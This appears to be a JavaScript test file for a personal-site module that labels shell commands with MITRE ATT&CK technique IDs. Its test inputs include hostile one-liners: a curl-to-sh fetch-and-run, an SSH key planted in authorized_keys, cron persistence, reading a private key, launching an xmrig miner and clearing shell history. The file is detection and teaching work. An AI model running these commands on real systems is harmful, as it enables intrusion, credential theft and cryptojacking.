// SPDX-FileCopyrightText: Copyright the personal-site contributors
// SPDX-License-Identifier: MIT

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { techniquesFor, SESSION, tacticTally, TACTICS } from '../src/scripts/shell-attack.js';

const ids = (c) => techniquesFor(c).map((t) => t.id);

test('techniquesFor: each pattern gives its ATT&CK technique', () => {
  assert.deepEqual(ids('uname -a'), ['T1082']);
  assert.deepEqual(ids('uname -srma'), ['T1082']);
  assert.deepEqual(ids('cat /proc/cpuinfo | grep name | wc -l'), ['T1082']);
  assert.deepEqual(ids('wget http://203.0.113.7/x.sh'), ['T1105']);
  assert.deepEqual(ids('curl -s http://203.0.113.7/k | sh'), ['T1105', 'T1059.004']);
  assert.deepEqual(ids('chmod +x x.sh'), ['T1222.002']);
  assert.deepEqual(ids('chmod 777 /tmp/.x'), ['T1222.002']);
  assert.deepEqual(ids('echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys'), ['T1098.004']);
  assert.deepEqual(ids('(crontab -l; echo "* * * * * x") | crontab -'), ['T1053.003']);
  assert.deepEqual(ids('cat ~/.ssh/id_rsa'), ['T1552.004']);
  assert.deepEqual(ids('./xmrig -o stratum+tcp://203.0.113.9:3333'), ['T1496']);
  assert.deepEqual(ids('history -c'), ['T1070.003']);
  assert.deepEqual(ids('unset HISTFILE'), ['T1070.003']);
});

test('techniquesFor: no clear pattern, no technique — never a guess', () => {
  for (const c of ['ls -la', 'cd /tmp; ls -la', 'cat README', 'wget --help', 'curl localhost',
    'echo hi | shasum', 'chmod', 'cat ~/.ssh/id_rsa.pub', 'uname', 'echo history', '', null]) {
    assert.deepEqual(ids(c), [], String(c));
  }
});

test('SESSION: each command with techniques has them; the exploration one has none', () => {
  const none = SESSION.filter((c) => ids(c).length === 0);
  assert.deepEqual(none, ['cd /tmp; ls -la']);
  // Only documentation addresses (RFC 5737).
  for (const c of SESSION) for (const ip of c.match(/\d+\.\d+\.\d+\.\d+/g) ?? []) assert.match(ip, /^203\.0\.113\./);
});

test('tacticTally: the session lights up 8 tactics, with no repeated techniques', () => {
  const t = tacticTally(SESSION);
  assert.deepEqual(t.map((x) => x.id), TACTICS.map((x) => x.id));
  assert.ok(t.every((x) => x.techniques.length > 0));
  assert.deepEqual(t.find((x) => x.id === 'TA0007').techniques, ['T1082']);
  assert.deepEqual(t.find((x) => x.id === 'TA0005').techniques, ['T1070.003']);
  assert.deepEqual(t.find((x) => x.id === 'TA0112').techniques, ['T1222.002']);
});
